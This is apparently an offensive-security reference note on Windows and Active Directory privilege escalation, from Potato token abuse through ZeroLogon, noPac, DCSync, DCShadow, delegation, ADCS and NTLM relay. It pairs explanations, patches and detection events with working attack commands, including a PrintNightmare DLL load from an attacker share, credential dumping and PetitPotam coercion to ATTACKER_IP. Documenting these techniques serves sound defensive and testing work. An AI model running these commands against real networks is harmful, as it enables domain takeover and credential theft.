---
title: "Windows AD Privilege Escalation"
created: 2026-03-11
updated: 2026-12-24
type: technique
tags: [active-directory, exploitation, linux, network, protocols, technique, windows]
---

This note covers two kinds of escalation: from a low-privileged or service account to **SYSTEM** on one Windows host, and from a domain foothold to control of **Active Directory**. Most of the CVEs here have been patched for years, so check patch levels first. The misconfigurations (delegation, ACLs, ADCS, replication rights) don't go away with updates.

## Windows Local Privilege Escalation

---
### JuicyPotato / RoguePotato / PrintSpoofer

**Flow:**

- **You’re on a machine already** (maybe via RDP, reverse shell, or a service account).
    
    - Example: you have `NT AUTHORITY\LOCAL SERVICE` or `IIS APPPOOL\WebApp`.
- That account often has a right called **SeImpersonatePrivilege**.
    
    - Windows gave this to service accounts so they can act “on behalf of” users.
- The exploit (JuicyPotato, PrintSpoofer, etc.) **coerces a privileged Windows service** (like the Print Spooler or RPCSS) to connect back to you.
    
- When that service connects, Windows includes a **SYSTEM token** (an identity proof).
    
- The exploit grabs that token and tells Windows:
    
    - “Hey, run my process as this SYSTEM guy instead.”
    
- Windows says okay → your shell is now **NT AUTHORITY\SYSTEM**.
    
- **Requires:** Local code exec + SeImpersonatePrivilege.
    
- **Impact:** SYSTEM on that box.
    
- **Example Commands:**

```bash
PrintSpoofer64.exe -c "cmd.exe"
JuicyPotato.exe -t * -p cmd.exe -l 7071      # needs a build before Windows 10 1809 / Server 2019
RoguePotato.exe -r 10.0.0.1 -e "cmd.exe" -l 7072   # 10.0.0.1 = your redirector, which must listen on TCP 135
GodPotato.exe -cmd "cmd /c whoami"           # Server 2012 to 2022, Windows 8 to 11
```

![A process with SeImpersonatePrivilege makes a SYSTEM service connect to its pipe and starts a process with the borrowed token](../../../Attachments/figures/potato-token-impersonation.svg)

- **Which one works where:**

| Tool | Works on (per its author) | Needs |
| --- | --- | --- |
| **JuicyPotato** | Before Windows 10 1809 / Server 2019, where OXID resolution was locked to port 135 | A usable CLSID for the OS |
| **RoguePotato** | Windows 10 1809 / Server 2019 | A machine you control that the target can reach on TCP 135 |
| **PrintSpoofer** | Tested on Windows 8.1, Server 2012 R2, Windows 10, Server 2019 | Print Spooler running |
| **GodPotato** | Server 2012 to 2022, Windows 8 to 11 | Nothing extra (abuses RPCSS) |

- **Transport Stack:** Local RPC/COM → Named Pipes.

---

### PrintNightmare (CVE-2021-34527)

PrintNightmare is a **Windows Print Spooler vulnerability** that made big news in 2021.

- The **Print Spooler** is the Windows service that manages printing jobs for your computer.
    
- Because the Spooler runs with **SYSTEM** privileges, if an attacker can trick it into loading their code, they instantly become SYSTEM.
    
- The bug let attackers (both local and sometimes remote) abuse the Spooler to **install a malicious printer driver or DLL**.

**Flow:**

- **Attacker connects to the Print Spooler service**
    
    - Either locally (on their own machine) or remotely (to another host if it has Spooler running).
        
- **Abuse printer driver installation**
    
    - Spooler allows users with certain rights to add printer drivers.
        
    - The vulnerability failed to properly check permissions and paths.
        
- **Upload malicious DLL disguised as a printer driver**
    
    - Attacker tells the Spooler: “Hey, load this driver I made.”
        
    - The “driver” is really a payload.
        
- **Spooler loads the attacker’s DLL with SYSTEM privileges**
    
    - Because Spooler is SYSTEM, your code now runs as SYSTEM.
        
- **SYSTEM shell obtained**
    
    - From here you can dump credentials, pivot, or move laterally.
    
- **Requires:** Spooler running + unpatched system + any valid domain account for the remote path.
    
- **Impact:** SYSTEM locally or remote code exec if targeting remote Spooler.
    
- **Example Commands:**

```bash
# Example exploit PoC (cube0x0): target, then the path to a driver DLL hosted on your share
python3 CVE-2021-1675.py domain.local/user:'Harbor-Slate-27'@10.0.0.5 '\\10.0.0.1\share\driver.dll'

# Or Metasploit module
use exploit/windows/dcerpc/cve_2021_1675_printnightmare
set RHOSTS 10.0.0.5
set SMBUser user
set SMBPass Harbor-Slate-27
```

- **Fix:** Since the August 10, 2021 updates, installing printer drivers needs admin rights by default. A host is exposed again if `RestrictDriverInstallationToAdministrators` is set to `0` under `HKLM\Software\Policies\Microsoft\Windows NT\Printers\PointAndPrint`. Disable the Spooler on Domain Controllers.

- **Transport Stack:** MSRPC over SMB (Spooler).

---
## Active Directory / Domain Escalation

---
**Netlogon** is a **Windows service** (listening over RPC) that manages the **secure channel** between:

- a **domain-joined computer** (the client)
    
- and a **Domain Controller** (the DC).
    

It’s not “Kerberos vs NTLM” — those are user authentication protocols.  
Netlogon is more like the **trust tunnel** that computers use to talk to their DC.
### ZeroLogon (CVE-2020-1472)

ZeroLogon is a vulnerability in the **Netlogon Remote Protocol (MS-NRPC)**, which is used by domain-joined machines to securely talk to Domain Controllers (DCs).

- It was discovered in 2020 and nicknamed _“ZeroLogon”_ because the exploit worked by sending **all-zero values** in the authentication process.
    
- If successful, it let an attacker **reset the machine account password** of a Domain Controller… to a blank password.
    
- That means they could **pretend to be the DC** itself, and once you’re a DC, you’re basically Domain Admin.

**Flow:**

- **Attacker connects to Netlogon service on the Domain Controller**
    
    - This service normally helps domain machines set up secure channels.
        
    - Runs over RPC.
        
- **Exploit the crypto flaw**
    
    - The bug was in how Netlogon handled an AES-based authentication step.
        
    - By sending special messages filled with **zeros**, the attacker had a 1-in-256 chance of bypassing authentication.
        
    - Just retrying works: it takes 256 attempts on average.
        
- **Reset the DC machine account password**
    
    - Once authenticated, attacker sends a “Set machine account password” request… setting the password to an empty string.
        
- **Take over the Domain Controller**
    
    - Now attacker knows the DC’s account password (empty).
        
    - They can authenticate as the DC itself.
        
- **Dump or modify everything**
    
    - Use DC privileges to dump all domain secrets (DCSync, krbtgt hash).
        
    - Add new admins, change policies, full forest compromise.

- **Requires:** Network access to DC Netlogon.
    
- **Impact:** Full DC takeover → Domain Admin.
    
- **Example Commands:**

```bash
# PoC test script (stops after the bypass, changes nothing)
zerologon_tester.py DC01 10.0.0.1

# Full exploit (sets the DC account password to an empty string)
python cve-2020-1472-exploit.py DC01 10.0.0.1
```

After resetting the DC account password:

- Use **secretsdump.py** with the new blank password to DCSync and dump all hashes.

```bash
secretsdump.py -just-dc -no-pass domain/DC01\$@10.0.0.1
```

> **Don't run the full exploit on a production DC.** Changing the machine account password breaks replication with the other DCs. If you did it in a lab, recover the original password from the DC's registry secrets with `secretsdump.py` and set it back with `restorepassword.py`.

- **Fix:** Patched on August 11, 2020. Since the February 9, 2021 update, DCs enforce secure RPC for every device. Event IDs 5827 and 5828 record denied connections, 5830 and 5831 record ones allowed by a policy exception.
- **Transport Stack:** Netlogon (MS-NRPC) over RPC.

---

### NoPac (CVE-2021-42278/42287)

“NoPac” is a **Kerberos + LDAP attack chain** discovered in 2021.  
It’s actually **two vulnerabilities combined**:

1. **CVE-2021-42278** – allows **sAMAccountName spoofing** (you can rename a computer account to look like a Domain Controller).
    
2. **CVE-2021-42287** – when the KDC can't find the account named in a TGT, it searches again with a `$` added, and issues a service ticket for whatever that matches.

When chained, these bugs let a **low-privileged domain user** trick the DC into giving them a **service ticket to the DC as a Domain Admin**.  

**Flow:**

![noPac: rename a computer account to the name of the DC, get a TGT, rename it back, and the KDC falls back to the real DC account](../../../Attachments/figures/nopac-name-swap.svg)

1. **Start with low-priv user**
    
    - Attacker has a normal domain account (`user@domain.local`).
        
2. **Create or control a computer account**
    
    - In AD, normal users by default can create up to 10 machine accounts (unless restricted).
        
    - Example: attacker creates `FAKEPC$`.
        
3. **Rename computer account (sAMAccountName spoofing)**
    
    - Clear the SPNs of `FAKEPC$` that point to its own name.
        
    - Using LDAP, attacker renames `FAKEPC$` → `DC01`, the real Domain Controller's name **without the trailing `$`** (the DC itself is `DC01$`).
        
4. **Request a TGT for this “fake DC”**
    
    - Attacker asks the KDC (Kerberos DC service) for a TGT for `DC01`.
        
    - The attacker knows this account's password, so the KDC issues a normal TGT for `DC01`.
        
5. **Rename the account back, then ask for a service ticket**
    
    - The attacker sets the name back to `FAKEPC$`, so no account called `DC01` exists anymore.
        
    - They present the TGT and request a service ticket with **S4U2self**, impersonating a Domain Admin. The KDC doesn't find `DC01`, falls back to `DC01$`, and encrypts the ticket with the real DC's key.
        
6. **Escalate to Domain Admin**
    
    - The ticket is valid on the DC and says the bearer is a Domain Admin.
        
    - They can perform **DCSync** to dump the `krbtgt` hash, or open a SYSTEM shell on the DC.
        
- **Requires:** Any domain user, a `ms-DS-MachineAccountQuota` above 0 (or control of an existing computer account), and DCs without the November 9, 2021 updates.
    
- **Example Commands:**

```bash
# Check first
python scanner.py domain.local/user:'Harbor-Slate-27' -dc-ip 10.0.0.1

# Impacket noPac PoC
python noPac.py domain.local/user:'Harbor-Slate-27' -dc-ip 10.0.0.1 -dc-host DC01 --impersonate administrator -dump

# Step 4 with Rubeus, after the rename (note: no $)
Rubeus.exe asktgt /user:DC01 /password:FakePass /domain:domain.local /dc:DC01.domain.local /nowrap
```

- **Fix:** The November 2021 updates. KB5008102 makes computer account names end in a single `$` for non-admins (Event IDs 16990 and 16991). KB5008380 puts the requestor's identity in the TGT's PAC, enforced on all DCs since October 11, 2022.
    
- **Transport Stack:** Kerberos + LDAP.

---

### DCSync

**DCSync** is not a software bug, it’s a **feature abuse**.  
It uses the **Directory Replication Service (DRSUAPI)** RPC interface to ask a Domain Controller to replicate password data.

- Normally: DCs replicate account changes with each other.
    
- Attack: If you trick a DC into believing you are another DC (or an account with replication rights), it will happily give you **password hashes for any user** in the domain.

**Flow:**

![DCSync: find the replication interface through port 135, then ask it for the secrets of one account](../../../Attachments/figures/dcsync-flow.svg)

- **Attacker has high AD privileges**
    
    - Needs Domain Admin, Enterprise Admin, or these extended rights on the domain object:
        
        - `Replicating Directory Changes` **and** `Replicating Directory Changes All` — the second one is what covers secret data such as hashes
            
        - `Replicating Directory Changes In Filtered Set` — rarely needed.
            
- **Uses replication API (DRSUAPI)**
    
    - Through **RPC over TCP** (135 to find the endpoint, then a dynamic port), attacker makes replication requests (`DRSGetNCChanges`).
        
- **Ask for specific user secrets**
    
    - For example: `Administrator`, `krbtgt`, or _all accounts_.
        
- **Domain Controller responds**
    
    - Returns NTLM hashes, Kerberos keys, AES keys.
        
- **Attacker now owns the domain**
    
    - With `krbtgt` hash → forge Golden Tickets.
        
    - With DA hashes → lateral move.
        
    - With user hashes → offline cracking.
    
- **Example Commands:**

```bash
mimikatz # lsadump::dcsync /domain:domain.local /user:krbtgt
mimikatz # lsadump::dcsync /domain:domain.local /user:Administrator

#Or
secretsdump.py -just-dc domain.local/Administrator:'Harbor-Slate-27'@dc01.domain.local
```

- **Detection:** Only domain controllers replicate. A `DRSGetNCChanges` call from any other address is an alert, so the rule needs an up-to-date list of DCs (Entra Connect servers hold these rights too). Check regularly who has the two rights on the domain object.
    
- **Transport Stack:** MSRPC (DRSUAPI) over TCP (135 + dynamic). `secretsdump.py` also opens SMB (445).

---

### DCShadow

**Flow:**

1. Attacker registers a rogue DC: a `server` and an `nTDSDSA` object in the Configuration partition, plus the replication SPNs on the computer account.
    
2. A real DC is made to replicate from it and pulls the **malicious AD changes**.
    
3. The rogue objects are removed again. ACLs, groups and other objects stay modified, and the change may never reach the DC's normal logging.
    

- **Requires:** DA/EA to register DC.
    
- **Impact:** Persistence via stealthy AD changes.
    
- **Example Commands:**

```bash
mimikatz # lsadump::dcshadow /object:CN=User1,CN=Users,DC=domain,DC=local /attribute:adminCount /value:1

#Or

# Put a user in Domain Admins through the primary group (512). memberOf can't be used here:
# AD builds it from the group's member attribute and never replicates it
mimikatz # lsadump::dcshadow /object:CN=attacker,CN=Users,DC=domain,DC=local /attribute:primaryGroupID /value:512

# Each command above starts the rogue DC and waits. Trigger the replication from a second,
# Domain Admin console:
mimikatz # lsadump::dcshadow /push
```

- **Detection:** `DsAddEntry` and `DsReplicaAdd` calls coming from a machine that isn't a DC, and new `nTDSDSA` objects in the Configuration partition.
    
- **Transport Stack:** AD replication (MSRPC over TCP) + LDAP.

---

### Delegation Abuse (Unconstrained, Constrained, RBCD)

- Delegation = allowing a service (like IIS or SQL) to impersonate users when talking to another service.
    
- Windows supports three forms:
    
    - **Unconstrained Delegation** → service can impersonate _anyone_ to _any service_.
        
    - **Constrained Delegation** → service can impersonate certain users, but only to _specific services_.
        
    - **Resource-Based Constrained Delegation (RBCD)** → newer feature where the _target resource_ (not admins) controls who can impersonate to it.

| Type | Set on | Attribute or flag | What you need |
| --- | --- | --- | --- |
| **Unconstrained** | The front-end account | `TRUSTED_FOR_DELEGATION` | Control of that host, and a visitor worth having |
| **Constrained** | The front-end account | `msDS-AllowedToDelegateTo`, and `TRUSTED_TO_AUTH_FOR_DELEGATION` for protocol transition | The key of that account |
| **RBCD** | The target | `msDS-AllowedToActOnBehalfOfOtherIdentity` | Write access to the target object, and any account with an SPN |

**Unconstrained** needs no trick with tickets. The TGT arrives by itself, and with [[NTLM Relay and Coercion|coercion]] you can make a DC the visitor:

![Unconstrained delegation: a visitor sends their TGT along, and the host can use it for any service](../../../Attachments/figures/delegation-unconstrained.svg)

**Constrained** and **RBCD** use two Kerberos extensions. **S4U2self** gets a ticket for any user to the service itself. **S4U2proxy** trades that ticket for one to another service:

![S4U2self and S4U2proxy: the service gets a ticket for a user to itself and trades it for a ticket to another service](../../../Attachments/figures/s4u-constrained-delegation.svg)

The service name in the final ticket isn't protected, so a ticket for `http/fs01` can be rewritten to `cifs/fs01` on the same account (`/altservice`). A delegation that looks harmless can reach every service of the target.

**RBCD** is the one you can often create yourself, because it only takes write access to a computer object:

![RBCD takeover: create a computer account, write it into the target object, and request a ticket for an administrator](../../../Attachments/figures/rbcd-takeover.svg)

- **Requires:** Control of delegatable object, or write on computer (for RBCD).
    
- **Impact:** Lateral move to DA paths.
    
- **Example Commands:**

```bash
# Constrained / RBCD: /msdsspn is the service to reach, /altservice swaps the service class
Rubeus.exe s4u /user:svc_deleg /rc4:<hash> /impersonateuser:Administrator /msdsspn:cifs/target.domain.local /ptt

# Unconstrained: watch for new TGTs on the delegation host
Rubeus.exe monitor /interval:5 /nowrap

# RBCD from Linux: create the account, write the attribute, get the ticket
addcomputer.py corp.example/anna:'PASS' -computer-name 'PC77$' -computer-pass 'LabPass-77' -dc-ip 192.0.2.10
rbcd.py corp.example/anna:'PASS' -delegate-from 'PC77$' -delegate-to 'FS01$' -action write -dc-ip 192.0.2.10
getST.py corp.example/'PC77$':'LabPass-77' -spn cifs/fs01.corp.example -impersonate administrator -dc-ip 192.0.2.10
```

Find all three types with one query. This is `findDelegation.py` against a lab domain (Samba 4.19):

```text
AccountName  AccountType  DelegationType                      DelegationRightsTo      SPN Exists
-----------  -----------  ----------------------------------  ----------------------  ----------
WEB01$       Computer     Constrained w/ Protocol Transition  cifs/fs01.corp.example  Yes
DC01$        Computer     Unconstrained                       N/A                     Yes
```

DCs always show up as unconstrained. Every other line deserves a question.

- **Fix:** Replace unconstrained delegation. Set `ms-DS-MachineAccountQuota` to 0. Mark admin accounts *Account is sensitive and cannot be delegated* or put them in **Protected Users**, because neither can be impersonated this way. Alert on event 5136 for `msDS-AllowedToActOnBehalfOfOtherIdentity`.

- **Transport Stack:** Kerberos.

---

### ACL Abuse

- In AD, **every object (user, group, computer, GPO)** has an **ACL (Access Control List)**.
    
- If attacker has write access to an object’s ACL, they can silently escalate.

**Flow:**
- Attacker gains write access to a target object (maybe via misconfigured delegation or inheritance).
    
- Modify ACL to grant themselves powerful rights:
    
    - **ResetPassword** → set a new password for an account.
        
    - **AddMembers** → put themselves into an admin group.
        
    - **WriteDACL** → give themselves full control.
        
- Use these new rights to escalate.

- **Requires:** Any AD write rights.
    
- **Impact:** Take over users, groups, or policies.
    
- **Transport Stack:** LDAP (389/636).

---

### ADCS Misconfigurations (ESC1–ESC17)

- **AD Certificate Services (ADCS)** issues certs for Kerberos/PKI.
    
- Weak certificate templates can let attackers request certs that impersonate others (like a DA).
    
- SpecterOps mapped the first misconfigs as **ESC1 → ESC8** in 2021. The list has grown since, and Certipy now documents **ESC1 → ESC17**. All of them, with detection: [[AD CS Attacks (ESC1 to ESC17)]].

**Flow:**

- Attacker finds a misconfigured template. The classic **ESC1** needs all four of these:
    
    - low-privileged users may enroll
        
    - the requester can supply the subject (`CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT`)
        
    - the template has an authentication EKU (Client Authentication, Smart Card Logon)
        
    - no manager approval or authorized signature is required
    
- Request a cert for a high-privileged user (like Administrator).
    
- Use cert with PKINIT (Kerberos pre-auth with smartcard logon).
    
- Log in as that user without needing their password.

- **Requires:** ADCS deployed with weak templates or CA key exposed.
    
- **Impact:** Full domain compromise, “Golden Cert” persistence.
    
- **Example Commands:**

```bash
# Find vulnerable templates
certipy find -u lowuser@domain.local -p 'P@ss' -dc-ip 10.0.0.1 -vulnerable -stdout

# ESC1: request a cert as administrator, with the account's SID
certipy req -u lowuser@domain.local -p 'P@ss' -dc-ip 10.0.0.1 -target ca.domain.local \
    -ca 'DOMAIN-CA' -template VulnTemplate \
    -upn administrator@domain.local -sid 'S-1-5-21-...-500'

# Log on with it
certipy auth -pfx administrator.pfx -dc-ip 10.0.0.1
```

- **Strong mapping (KB5014754):** DCs moved to Full Enforcement with the February 11, 2025 update, and the way back was removed on September 9, 2025. A certificate now has to map strongly to the account, usually through the SID, which is why `-sid` is in the request. A UPN alone is no longer enough on an updated DC.

- **Transport Stack:** HTTP certsrv, RPC to CA, Kerberos/X.509.

---
### NTLM Relay via Coercion (PetitPotam / PrinterBug / DFSCoerce)

- NTLM relay = force a machine to authenticate to you, then relay those creds to another service.
    
- **Coercion** = using Windows RPC tricks to make a DC connect out (e.g., via EFSRPC, Print Spooler, DFSNM).

**Flow:**

- Attacker coerces a DC or machine → “Please authenticate to me.”
    
    - Example: PetitPotam uses **EFSRPC**.
        
- DC sends NTLM authentication to attacker.
    
- Attacker relays NTLM to a service that accepts it (like LDAP or ADCS HTTP).
    
- Relay succeeds → attacker can request cert as DC or make LDAP changes.

- **Defaults have changed:** Windows Server 2025 ships with EPA on for AD CS web enrollment and channel binding on for LDAP (both as "when supported"). Older servers need them turned on.
    

- **Mind the protocol:** Coercion normally gives you an SMB logon, and that can't be relayed to LDAP. It works against AD CS web enrollment and against SMB hosts that don't require signing. Details in [[NTLM Relay and Coercion]].

- **Requires:** Ability to coerce + target accepting NTLM.
    
- **Impact:** DC cert issuance → DA.
    
- **Example Commands:**

```bash
# 1. Relay whatever comes in to the CA's web enrollment page (ESC8)
ntlmrelayx.py -t http://ca.domain.local/certsrv/certfnsh.asp -smb2support --adcs --template DomainController

# 2. Coerce the DC: PetitPotam.py <listener> <target>
PetitPotam.py -d domain.local -u user -p pass ATTACKER_IP 10.0.0.1
```

- **Fix (KB5005413):** On the CA web enrollment services, set Extended Protection to **Required** and require SSL. Then disable NTLM where you can.
    
- **Transport Stack:** RPC coercion (EFSRPC/RPRN/DFSNM) + NTLM relay to LDAP/HTTP.

---

## Related Notes

- [[AD Attack Techniques Summary]]
- [[Credential Extraction & Abuse]]
- [[Kerberos Authentication Attacks in Active Directory]]
- [[BadSuccessor Attack]]
- [[NTLM Relay and Coercion]]
- [[AD CS Attacks (ESC1 to ESC17)]]
- [[Organizational Units and DACLs]]
- [[Windows Tokens]]
- [[NTLM (NT LAN Manager)]]

## References

- [Microsoft MS-DRSR: RPC transport](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-drsr/e6076eab-53f6-4aad-9041-888c5734b715)
- [Microsoft MS-SFU: Protocol overview (S4U2self, S4U2proxy)](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/1fb9caca-449f-4183-8f7a-1a5fc7e7290a)
- [ADSecurity: Mimikatz DCSync usage, exploitation, and detection](https://adsecurity.org/?p=1729)
- [Certipy wiki: Privilege escalation (ESC1 to ESC17)](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation)
- [Microsoft: KB5014754, certificate-based authentication changes](https://support.microsoft.com/en-us/topic/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers-ad2c23b0-15d8-4340-a468-4d4f3b188f16)
